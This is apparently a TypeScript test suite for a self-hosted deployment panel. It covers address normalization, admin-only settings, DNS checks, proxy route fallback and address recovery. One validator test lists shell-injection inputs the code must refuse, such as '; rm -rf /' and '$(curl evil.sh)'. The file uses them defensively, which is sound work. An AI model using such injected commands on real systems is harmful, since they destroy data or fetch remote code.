import { test, before, after, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";

import type { PGlite } from "@electric-sql/pglite";
import { eq } from "drizzle-orm";

import { makeTestDb, type TestDb } from "../db/test-harness";
import { __setTestDb, __resetTestDb } from "../db/client";
import { instanceSettings } from "../db/schema/control-plane/instance";
import { servers } from "../db/schema/control-plane/servers";
import { passkey, session } from "../db/schema/auth";
import { runWithIdentity } from "../auth/request-context";
import {
  seedIdentity,
  TRUNCATE_IDENTITY,
  TEAM_A,
} from "./identity-test-helpers";
import { seedServerRow, TRUNCATE_INFRA } from "./infra-test-helpers";
import {
  __setDnsResolve4ForTest,
  __setDnsResolve6ForTest,
  __resetDnsResolve4ForTest,
} from "./domains/dns-check";
import {
  noRouteReason,
  normalizePanelUrl,
  checkPanelDns,
} from "./instance-settings/panel-address";
import { getPanelAddressImpact } from "./instance-settings/panel-address-impact";
import { forgetRoutedFallback } from "./instance-settings/panel-fallback";
import { probePanel } from "./instance-settings/panel-probe";
import { runWithLocale } from "../i18n/request-locale";
import {
  dismissNetworkIsolationNotice,
  networkSweepFailures,
} from "../deploy/network-migration";
import {
  getPanelHttps,
  moveWithRollback,
  setPanelFallback,
  setPanelUrl,
  applyRecoveredPanelAddress,
  movePanelOffHttp,
} from "./instance-settings/panel-route";
import { requestPanelAddress } from "../../scripts/recover";
import {
  getInstanceSettings,
  instancePublicBaseUrl,
  setUsageReportsEnabled,
  usageReportState,
} from "./instance-settings/settings-store";
import { activities } from "../db/schema/control-plane/activity";
import { panelRoute, withPanelRoute } from "../deploy/traefik-stack";
import { onPlainHttp } from "../deploy/traefik-stack-test-helpers";
import { rememberPanelUrl } from "./instance-settings/settings-store";
import { __setAgentConnectorForTest } from "../infra/agent-client/connect";
import type { AgentConnection } from "../infra/agent-client/connection";
import { AgentUnreachableError } from "../infra/agent-client/errors";

let db: TestDb;
let pg: PGlite;

const ADMIN = "admin1";
const MEMBER = "member2";

before(async () => {
  ({ db, pg } = await makeTestDb());
  __setTestDb(db);
});

after(async () => {
  __resetTestDb();
  await pg.close();
});

beforeEach(async () => {
  await pg.exec(TRUNCATE_IDENTITY);
  await seedIdentity(db, {
    users: [
      { id: ADMIN, teamId: TEAM_A, role: "owner", isInstanceAdmin: true },
      { id: MEMBER, teamId: TEAM_A, role: "member", isInstanceAdmin: false },
    ],
  });
});

const asUser = <T>(userId: string, fn: () => Promise<T>): Promise<T> =>
  runWithIdentity({ userId, teamId: TEAM_A }, fn);

test("a bare domain is stored as an https URL", () => {
  assert.equal(
    normalizePanelUrl("deplo.example.com"),
    "https://deplo.example.com",
  );
  assert.equal(
    normalizePanelUrl("  deplo.example.com/  "),
    "https://deplo.example.com",
  );
  assert.equal(
    normalizePanelUrl("http://deplo.internal"),
    "https://deplo.internal",
  );
});

test("an IPv4 is a panel address, an IPv6 is not", () => {
  assert.equal(normalizePanelUrl("10.0.0.4"), "https://10.0.0.4");
  assert.throws(
    () => normalizePanelUrl("https://[2a01:4f8::1]"),
    /domain name, not an IP address/,
  );
});

test("anything that could escape a shell, or carry credentials, is refused", () => {
  for (const bad of [
    "deplo.example.com; rm -rf /",
    "deplo.example.com && curl evil.sh",
    "$(curl evil.sh)",
    "deplo.example.com`id`",
    "https://user:pw@deplo.example.com",
    "https://deplo.example.com/some/path",
    "ftp://deplo.example.com",
    "not a host",
  ]) {
    assert.throws(
      () => normalizePanelUrl(bad),
      new RegExp("."),
      `must refuse ${bad}`,
    );
  }
});

test("dismissing the network notice zeroes the count, and only an admin can", async () => {
  await db.insert(instanceSettings).values({
    id: "default",
    networkSweepFailed: 5,
    updatedAt: new Date().toISOString(),
  });

  await assert.rejects(asUser(MEMBER, () => dismissNetworkIsolationNotice()));
  assert.equal(await networkSweepFailures(), 5);

  await asUser(ADMIN, () => dismissNetworkIsolationNotice());
  assert.equal(await networkSweepFailures(), 0);
});

test("the settings name the instance owner, and null when nobody holds it", async () => {
  assert.equal(
    (await asUser(ADMIN, () => getInstanceSettings())).ownerName,
    null,
  );

  await db.insert(instanceSettings).values({
    id: "default",
    ownerUserId: ADMIN,
    updatedAt: new Date().toISOString(),
  });
  assert.equal(
    (await asUser(ADMIN, () => getInstanceSettings())).ownerName,
    ADMIN,
  );
});

test("only an instance admin can move the address", async () => {
  await assert.rejects(
    () => asUser(MEMBER, () => setPanelUrl("deplo.example.com")),
    /admin/i,
  );
  await assert.rejects(
    () => asUser(MEMBER, () => getInstanceSettings()),
    /admin/i,
  );
});

test("a stored address wins over the one the box was installed with", async (t) => {
  const previous = process.env.DEPLO_PUBLIC_URL;
  process.env.DEPLO_PUBLIC_URL = "https://installed.example.com";
  t.after(() => {
    if (previous === undefined) delete process.env.DEPLO_PUBLIC_URL;
    else process.env.DEPLO_PUBLIC_URL = previous;
  });

  assert.equal(
    await asUser(ADMIN, () => instancePublicBaseUrl()),
    "https://installed.example.com",
  );

  const saved = await asUser(ADMIN, () => setPanelUrl("moved.example.com"));
  assert.equal(saved.panelUrl, "https://moved.example.com");
  assert.equal(saved.panelUrlSource, "stored");
  assert.equal(
    await asUser(ADMIN, () => instancePublicBaseUrl()),
    "https://moved.example.com",
  );

  const cleared = await asUser(ADMIN, () => setPanelUrl(null));
  assert.equal(cleared.storedPanelUrl, null);
  assert.equal(cleared.panelUrl, "https://installed.example.com");
  assert.equal(cleared.panelUrlSource, "environment");
});

async function seedPasskeyAndSession(rpId: string) {
  await db.insert(passkey).values({
    id: `pk_${rpId}`,
    userId: ADMIN,
    publicKey: "public",
    credentialID: `cred_${rpId}`,
    counter: 0,
    deviceType: "singleDevice",
    backedUp: false,
    rpId,
  });
  await db.insert(session).values({
    id: "sess_1",
    userId: ADMIN,
    token: "token_1",
    expiresAt: new Date(Date.now() + 60 * 60 * 1000),
  });
}

const withPanelUrl = async <T>(
  url: string,
  fn: () => Promise<T>,
): Promise<T> => {
  const previous = process.env.DEPLO_PUBLIC_URL;
  process.env.DEPLO_PUBLIC_URL = url;
  const { setStoredPublicBaseUrl } = await import("../public-url");
  setStoredPublicBaseUrl(url);
  try {
    return await fn();
  } finally {
    setStoredPublicBaseUrl(null);
    if (previous === undefined) delete process.env.DEPLO_PUBLIC_URL;
    else process.env.DEPLO_PUBLIC_URL = previous;
  }
};

test("an address that does not move counts nothing", async () => {
  await withPanelUrl("https://deplo.example.com", async () => {
    await seedPasskeyAndSession("deplo.example.com");
    const impact = await asUser(ADMIN, () =>
      getPanelAddressImpact("deplo.example.com"),
    );
    assert.equal(impact.hostChanges, false);
    assert.equal(impact.schemeChanges, false);
    assert.equal(
      impact.passkeys,
      0,
      "nothing is lost by saving the same address",
    );
    assert.equal(impact.sessions, 0);
  });
});

test("a new hostname counts the passkeys and sessions it takes with it", async () => {
  await withPanelUrl("https://deplo.example.com", async () => {
    await seedPasskeyAndSession("deplo.example.com");
    const impact = await asUser(ADMIN, () =>
      getPanelAddressImpact("moved.example.com"),
    );
    assert.equal(impact.hostChanges, true);
    assert.equal(impact.passkeys, 1);
    assert.equal(impact.passkeyPeople, 1);
    assert.equal(impact.sessions, 1);
    assert.equal(impact.sessionPeople, 1);
  });
});

test("a passkey minted for another address is not counted as a loss", async () => {
  await withPanelUrl("https://deplo.example.com", async () => {
    await seedPasskeyAndSession("previous.example.com");
    const impact = await asUser(ADMIN, () =>
      getPanelAddressImpact("moved.example.com"),
    );
    assert.equal(impact.passkeys, 0);
    assert.equal(impact.sessions, 1);
  });
});

test("only an instance admin can ask what an address would break", async () => {
  await assert.rejects(
    () => asUser(MEMBER, () => getPanelAddressImpact("moved.example.com")),
    /admin/i,
  );
});

test("how the panel is served is instance-admin only", async () => {
  await assert.rejects(() => asUser(MEMBER, () => getPanelHttps()), /admin/i);
});

test("a Deplo whose own host is not added as a server says so, rather than failing", async () => {
  const cert = await asUser(ADMIN, () => getPanelHttps());
  assert.equal(cert.domain, null);
  assert.equal(cert.fallbackDomain, null);
  assert.equal(cert.enabled, false);
  assert.equal(cert.certificateTrusted, null);
  assert.match(cert.unavailable ?? "", /not added here yet/i);
});

test("storing an address still works when there is no route of ours to move", async () => {
  const saved = await asUser(ADMIN, () => setPanelUrl("still.example.com"));
  assert.equal(saved.panelUrl, "https://still.example.com");
});

const ROUTE = {
  domain: "old.example.com",
  fallbackDomain: "deplo-cb007109.nip.io",
  certResolver: "letsencrypt",
  target: "http://deplo:3000",
};

test("an address that does not answer puts the panel back where it was", async () => {
  const applied: string[] = [];
  await assert.rejects(
    () =>
      moveWithRollback({
        from: ROUTE,
        to: { ...ROUTE, domain: "new.example.com" },
        apply: async (route) => {
          applied.push(route.domain);
        },
        probe: async () => ({
          url: "https://new.example.com",
          ok: false,
          error:
            "https://new.example.com did not answer (getaddrinfo ENOTFOUND)",
        }),
      }),
    /did not answer[\s\S]*still on old\.example\.com/i,
  );
  assert.deepEqual(applied, ["new.example.com", "old.example.com"]);
});

test("an answer cut halfway is a failed probe, not one that waits for ever", async (t) => {
  const server = createServer((_req, res) => {
    res.writeHead(200, { "content-length": "100" });
    res.write("{", () => res.destroy());
  });
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  t.after(() => server.close());
  const { port } = server.address() as AddressInfo;
  const reached = await Promise.race([
    asUser(ADMIN, () => probePanel(`http://127.0.0.1:${port}`)),
    new Promise<null>((r) => setTimeout(() => r(null), 3_000).unref()),
  ]);
  assert.equal(reached?.ok, false);
});

test("an address that answers is kept, and nothing is put back", async () => {
  const applied: string[] = [];
  await moveWithRollback({
    from: ROUTE,
    to: { ...ROUTE, domain: "new.example.com" },
    apply: async (route) => {
      applied.push(route.domain);
    },
    probe: async () => ({
      url: "https://new.example.com",
      ok: true,
      error: null,
    }),
  });
  assert.deepEqual(applied, ["new.example.com"]);
});

test("no route of ours: only a panel with no domain at all is a refusal", () => {
  assert.match(
    noRouteReason("http://203.0.113.10:3000") ?? "",
    /domain address/i,
  );
  assert.match(noRouteReason("http://203.0.113.10") ?? "", /domain address/i);
  assert.match(noRouteReason("http://localhost:3000") ?? "", /domain address/i);

  assert.equal(noRouteReason("https://deplo.example.com"), null);
  assert.equal(noRouteReason("https://deplo.203-0-113-10.nip.io"), null);
});

test("a refused panel address reads in the panel's language and keeps English as its message", () => {
  runWithLocale("it", () =>
    assert.throws(() => normalizePanelUrl("https://[2a01:4f8::1]"), {
      message:
        "The panel address is a domain name, not an IP address. Deplo generates one for you if you have none.",
      localized:
        "L'indirizzo del pannello è un nome di dominio, non un indirizzo IP. Deplo ne genera uno per te se non ne hai.",
    }),
  );
});

test("Anonymous usage statistics is ON by default, and only an instance admin can turn it off", async () => {
  await pg.exec("truncate table activities restart identity cascade;");
  const before = await asUser(ADMIN, () => getInstanceSettings());
  assert.equal(before.usageReportsEnabled, true);
  assert.equal(before.usageReportLastSentAt, null);
  assert.equal(before.usageReportsForcedOff, false);

  await assert.rejects(
    asUser(MEMBER, () => setUsageReportsEnabled(false)),
    /admin/i,
    "a team seat must not decide this for the instance",
  );
  assert.equal(
    (await asUser(ADMIN, () => getInstanceSettings())).usageReportsEnabled,
    true,
  );

  const after = await asUser(ADMIN, () => setUsageReportsEnabled(false));
  assert.equal(after.usageReportsEnabled, false);
  const rows = await db
    .select({ message: activities.message, type: activities.type })
    .from(activities);
  assert.deepEqual(rows, [
    { type: "instance", message: "Turned off anonymous usage statistics" },
  ]);
});

test("turning usage statistics off clears the instance id; on leaves it for the sender to mint", async () => {
  await pg.exec("truncate table activities restart identity cascade;");
  await db.insert(instanceSettings).values({
    id: "default",
    usageInstanceId: "11111111-1111-4111-8111-111111111111",
    usageInstanceIdMintedAt: "2026-01-01T00:00:00.000Z",
    usageReportSentAt: "2026-01-02T00:00:00.000Z",
    updatedAt: "2026-01-02T00:00:00.000Z",
  });

  await asUser(ADMIN, () => setUsageReportsEnabled(false));
  let state = await usageReportState();
  assert.equal(state.enabled, false);
  assert.equal(state.instanceId, null, "off severs the history");
  assert.equal(state.mintedAt, null);
  assert.equal(
    state.lastSentAt,
    "2026-01-02T00:00:00.000Z",
    "the last-sent date stays so the card can still say when",
  );

  await asUser(ADMIN, () => setUsageReportsEnabled(true));
  state = await usageReportState();
  assert.equal(state.enabled, true);
  assert.equal(state.instanceId, null, "a fresh id is the sender's to mint");

  const rows = await db
    .select({ message: activities.message })
    .from(activities)
    .orderBy(activities.createdAt);
  assert.deepEqual(
    rows.map((r) => r.message),
    [
      "Turned off anonymous usage statistics",
      "Turned on anonymous usage statistics",
    ],
  );
});

test("DO_NOT_TRACK=1 shows the switch as forced off by the install", async () => {
  const prev = process.env.DO_NOT_TRACK;
  process.env.DO_NOT_TRACK = "1";
  try {
    const s = await asUser(ADMIN, () => getInstanceSettings());
    assert.equal(s.usageReportsForcedOff, true);
    assert.equal(s.usageReportsEnabled, true, "the stored switch is untouched");
  } finally {
    if (prev === undefined) delete process.env.DO_NOT_TRACK;
    else process.env.DO_NOT_TRACK = prev;
  }
});

const HOST_IP = "203.0.113.10";

test("the panel's DNS check classifies the address the instance answers on", async () => {
  const prevIp = process.env.DEPLO_SERVER_IP;
  process.env.DEPLO_SERVER_IP = HOST_IP;
  await pg.exec(TRUNCATE_INFRA);
  await seedServerRow(db, {
    id: "srv_self",
    ip: HOST_IP,
    host: HOST_IP,
    deploHost: true,
  });
  await asUser(ADMIN, () => setPanelUrl("https://panel.example.com"));

  const at = async (ips: string[]) => {
    __setDnsResolve4ForTest(async () => ips);
    return asUser(ADMIN, () => checkPanelDns());
  };

  try {
    assert.equal((await at([HOST_IP])).status, "valid");
    assert.equal((await at(["104.16.0.1"])).status, "cloudflare");
    const off = await at(["198.51.100.7"]);
    assert.equal(off.status, "misconfigured");
    assert.deepEqual(off.resolved, ["198.51.100.7"]);
    assert.equal((await at([])).status, "pending");
    assert.equal((await at([])).host, "panel.example.com");
    // An address being typed is checked before the panel moves to it.
    const typed = (address: string) =>
      asUser(ADMIN, () => checkPanelDns(address));
    assert.deepEqual(
      [(await typed("new.example.com")).host, (await typed("no/way")).status],
      ["new.example.com", "unknown"],
    );

    await asUser(ADMIN, () => setPanelUrl(null));
    await withPanelUrl(`http://${HOST_IP}:3000`, async () => {
      assert.equal((await at([HOST_IP])).status, "unknown");
    });
  } finally {
    __resetDnsResolve4ForTest();
    if (prevIp === undefined) delete process.env.DEPLO_SERVER_IP;
    else process.env.DEPLO_SERVER_IP = prevIp;
  }
});

test("on an IPv6-only instance the panel's DNS check reads the AAAA record", async () => {
  const V6 = "2001:db8::10";
  const prevIp = process.env.DEPLO_SERVER_IP;
  process.env.DEPLO_SERVER_IP = V6;
  await pg.exec(TRUNCATE_INFRA);
  await seedServerRow(db, {
    id: "srv_self",
    ip: V6,
    host: V6,
    deploHost: true,
  });
  await asUser(ADMIN, () => setPanelUrl("https://panel.example.com"));

  const at = async (aaaa: string[]) => {
    __setDnsResolve4ForTest(async () => []);
    __setDnsResolve6ForTest(async () => aaaa);
    return asUser(ADMIN, () => checkPanelDns());
  };

  try {
    const ok = await at([V6]);
    assert.equal(ok.status, "valid");
    assert.equal(ok.ipv6, V6);
    assert.equal((await at(["2001:db8::99"])).status, "misconfigured");
    assert.equal((await at([])).status, "pending");
  } finally {
    __resetDnsResolve4ForTest();
    if (prevIp === undefined) delete process.env.DEPLO_SERVER_IP;
    else process.env.DEPLO_SERVER_IP = prevIp;
  }
});

test("only an instance admin may ask", async () => {
  await assert.rejects(() => asUser(MEMBER, () => checkPanelDns()));
});

// What this install was born with, and what Deplo mints for the same IP today.
const FALLBACK = "deplo-cb00710a.nip.io";
const MINTED = "deplo-cb00710a.deplo.site";

const TRAEFIK_STACK = `services:
  traefik:
    image: traefik:v3.7
    container_name: deplo-traefik
    command:
      - --entrypoints.web.address=:80
      - --entrypoints.websecure.address=:443
      - --certificatesresolvers.letsencrypt.acme.email=ops@acme.com
`;

const panelStack = (domain = "panel.example.com") =>
  withPanelRoute(TRAEFIK_STACK, {
    domain,
    fallbackDomain: FALLBACK,
    certResolver: "letsencrypt",
    target: "http://deplo:3000",
  });

function fakeHost(yaml: string) {
  const state = { yaml };
  __setAgentConnectorForTest(async () => {
    const conn = {
      hello: async () => ({ capabilities: ["hostops"] }),
      hostInfo: async () => ({ traefikComposeYaml: state.yaml }),
      traefikConfig: async (req: { composeYaml: string }) => {
        if (req.composeYaml) state.yaml = req.composeYaml;
        return { ok: true, error: "" };
      },
      close: () => {},
    };
    return conn as unknown as AgentConnection;
  });
  return state;
}

async function withSelfServer<T>(
  t: { after: (fn: () => void) => void },
  fn: () => Promise<T>,
): Promise<T> {
  const prevIp = process.env.DEPLO_SERVER_IP;
  process.env.DEPLO_SERVER_IP = HOST_IP;
  await pg.exec(TRUNCATE_INFRA);
  await seedServerRow(db, {
    id: "srv_panel",
    ip: HOST_IP,
    host: HOST_IP,
    deploHost: true,
  });
  forgetRoutedFallback();
  t.after(() => {
    __setAgentConnectorForTest();
    forgetRoutedFallback();
    if (prevIp === undefined) delete process.env.DEPLO_SERVER_IP;
    else process.env.DEPLO_SERVER_IP = prevIp;
  });
  return fn();
}

test("the backup address goes off, and stays off when the scheme moves", async (t) => {
  await withSelfServer(t, async () => {
    const host = fakeHost(panelStack());
    assert.equal(
      (await asUser(ADMIN, getPanelHttps)).fallbackDomain,
      FALLBACK,
      "it reads what Traefik routes, not what Deplo would mint now",
    );

    const before = await asUser(ADMIN, () =>
      getPanelAddressImpact("moved.example.com"),
    );
    assert.equal(
      before.panelFallbackUrl,
      `https://${FALLBACK}`,
      "the way back in has to be the host that answers, not the one Deplo would mint",
    );

    const off = await asUser(ADMIN, () => setPanelFallback(false));
    assert.equal(off.panelFallbackDisabled, true);
    assert.equal(panelRoute(host.yaml)?.fallbackDomain, null);

    host.yaml = onPlainHttp(host.yaml);
    await rememberPanelUrl("http://panel.example.com");
    assert.equal(await movePanelOffHttp(), "https://panel.example.com");
    assert.equal(panelRoute(host.yaml)?.https, true);
    assert.equal(panelRoute(host.yaml)?.fallbackDomain, null);

    const impact = await asUser(ADMIN, () =>
      getPanelAddressImpact("moved.example.com"),
    );
    assert.equal(impact.panelFallbackUrl, null);

    const on = await asUser(ADMIN, () => setPanelFallback(true));
    assert.equal(on.panelFallbackDisabled, false);
    assert.equal(panelRoute(host.yaml)?.fallbackDomain, MINTED);
    assert.equal(on.panelFallbackUrl, `https://${MINTED}`);
  });
});

test("a panel left on plain http moves to https at start, once", async (t) => {
  await withSelfServer(t, async () => {
    const host = fakeHost(onPlainHttp(panelStack()));
    await rememberPanelUrl("http://panel.example.com");
    assert.equal(await movePanelOffHttp(), "https://panel.example.com");
    const route = panelRoute(host.yaml)!;
    assert.equal(route.https, true);
    assert.equal(route.certResolver, "letsencrypt");
    assert.equal(route.fallbackDomain, FALLBACK);
    assert.equal(
      (await asUser(ADMIN, getInstanceSettings)).panelUrl,
      "https://panel.example.com",
    );
    assert.equal(await movePanelOffHttp(), null, "nothing left to move");
  });
});

test("an update that already moved the route leaves only the stored address to follow", async (t) => {
  await withSelfServer(t, async () => {
    const host = fakeHost(panelStack());
    const before = host.yaml;
    await rememberPanelUrl("http://panel.example.com");
    assert.equal(await movePanelOffHttp(), "https://panel.example.com");
    assert.equal(host.yaml, before, "the proxy is not restarted for nothing");
  });
});

test("an address the proxy does not route keeps its scheme", async (t) => {
  await withSelfServer(t, async () => {
    fakeHost(panelStack());
    await rememberPanelUrl("http://elsewhere.example.com:3000");
    assert.equal(await movePanelOffHttp(), null);
  });
});

test("a panel moved onto an IP address orders no certificate for it", async (t) => {
  await withSelfServer(t, async () => {
    const host = fakeHost(panelStack());
    await requestPanelAddress("http://100.102.78.26");
    assert.equal(await applyRecoveredPanelAddress(), "https://100.102.78.26");
    const own = /Host\(`100\.102\.78\.26`\)\n(?:.*\n){4} +tls: \{\}/;
    assert.match(host.yaml, own);
    await asUser(ADMIN, () => setPanelFallback(false));
    await asUser(ADMIN, () => setPanelFallback(true));
    assert.match(host.yaml, own);
  });
});

test("an address is not kept while the panel's own server cannot route it", async (t) => {
  await withSelfServer(t, async () => {
    await db
      .update(servers)
      .set({ agentCertFingerprint: "fp", agentCertPem: "pem" })
      .where(eq(servers.id, "srv_panel"));
    __setAgentConnectorForTest(async () => {
      throw new AgentUnreachableError("restarting");
    });
    await assert.rejects(
      asUser(ADMIN, () => setPanelUrl("moved.example.com")),
      /restarting/,
    );
    const { storedPanelUrl } = await asUser(ADMIN, () => getInstanceSettings());
    assert.equal(storedPanelUrl, null);
  });
});

test("the generated address cannot be turned off while it IS the address", async (t) => {
  await withSelfServer(t, async () => {
    fakeHost(panelStack(FALLBACK));
    await assert.rejects(
      () => asUser(ADMIN, () => setPanelFallback(false)),
      /panel's own address/i,
      "there would be no route left at all",
    );
    await assert.rejects(
      () => asUser(MEMBER, () => setPanelFallback(false)),
      /admin/i,
    );
  });
});

test("the settings never wait on the panel's own server, and show its proxy's name once it has answered", async (t) => {
  await withSelfServer(t, async () => {
    let answer = () => {};
    const answered = new Promise<void>((r) => (answer = r));
    __setAgentConnectorForTest(async () => {
      const conn = {
        hello: async () => ({ capabilities: ["hostops"] }),
        hostInfo: async () => {
          await answered;
          return { traefikComposeYaml: panelStack() };
        },
        close: () => {},
      };
      return conn as unknown as AgentConnection;
    });
    const fallbackHost = async () => {
      const url = (await asUser(ADMIN, getInstanceSettings)).panelFallbackUrl;
      return url ? new URL(url).hostname : null;
    };

    const started = Date.now();
    assert.equal(await fallbackHost(), MINTED, "the name Deplo derives");
    assert.ok(Date.now() - started < 1_000, "it did not wait for the proxy");

    answer();
    const deadline = Date.now() + 5_000;
    while ((await fallbackHost()) !== FALLBACK && Date.now() < deadline)
      await new Promise((r) => setTimeout(r, 20));
    assert.equal(
      await fallbackHost(),
      FALLBACK,
      "then the name the proxy routes",
    );
  });
});

// https://deplo.build/docs/operations/recovery: a panel whose address broke still reaches its own server.
test("`deplo recover panel-address` reaches no server: it leaves the move for the running panel", async (t) => {
  await withSelfServer(t, async () => {
    let reached = 0;
    __setAgentConnectorForTest(async () => {
      reached++;
      return null;
    });
    const asked = await requestPanelAddress("http://recovered.example.com");
    assert.deepEqual(asked, {
      server: "srv_panel",
      domain: "recovered.example.com",
    });
    assert.equal(reached, 0, "nothing tried to reach a server");
    const [row] = await db
      .select({
        domain: instanceSettings.panelMoveDomain,
        url: instanceSettings.panelUrl,
      })
      .from(instanceSettings);
    assert.deepEqual(
      { ...row },
      { domain: "recovered.example.com", url: null },
    );
  });
});

test("the running panel makes the move over its own server's link, says so, and forgets the request", async (t) => {
  await withSelfServer(t, async () => {
    await pg.exec(`truncate table activities cascade;`);
    const host = fakeHost(panelStack());
    await requestPanelAddress("recovered.example.com");

    assert.equal(
      await applyRecoveredPanelAddress(),
      "https://recovered.example.com",
    );
    const route = panelRoute(host.yaml)!;
    assert.equal(route.domain, "recovered.example.com");
    assert.equal(route.https, true);
    assert.equal(route.fallbackDomain, FALLBACK, "the way back in stays");
    assert.equal(
      (await asUser(ADMIN, getInstanceSettings)).panelUrl,
      "https://recovered.example.com",
    );
    const log = await db.select({ m: activities.message }).from(activities);
    assert.deepEqual(
      log.map((r) => r.m),
      [
        "Moved the panel to https://recovered.example.com, as deplo recover asked",
      ],
    );

    const moved = host.yaml;
    assert.equal(await applyRecoveredPanelAddress(), null, "asked once");
    assert.equal(host.yaml, moved);
  });
});

test("the generated address turns the backup address back on", async (t) => {
  await withSelfServer(t, async () => {
    const host = fakeHost(panelStack());
    await db
      .insert(instanceSettings)
      .values({
        id: "default",
        panelFallbackDisabled: true,
        updatedAt: "2026-10-29T00:00:00.000Z",
      })
      .onConflictDoUpdate({
        target: instanceSettings.id,
        set: { panelFallbackDisabled: true },
      });
    const asked = await requestPanelAddress("-");
    assert.match(asked.domain, /^deplo-[0-9a-f]+\.deplo\.site$/);

    const url = await applyRecoveredPanelAddress();
    assert.equal(url, `https://${asked.domain}`);
    assert.equal(panelRoute(host.yaml)?.domain, asked.domain);
    assert.equal(
      (await asUser(ADMIN, getInstanceSettings)).panelFallbackDisabled,
      false,
    );
  });
});
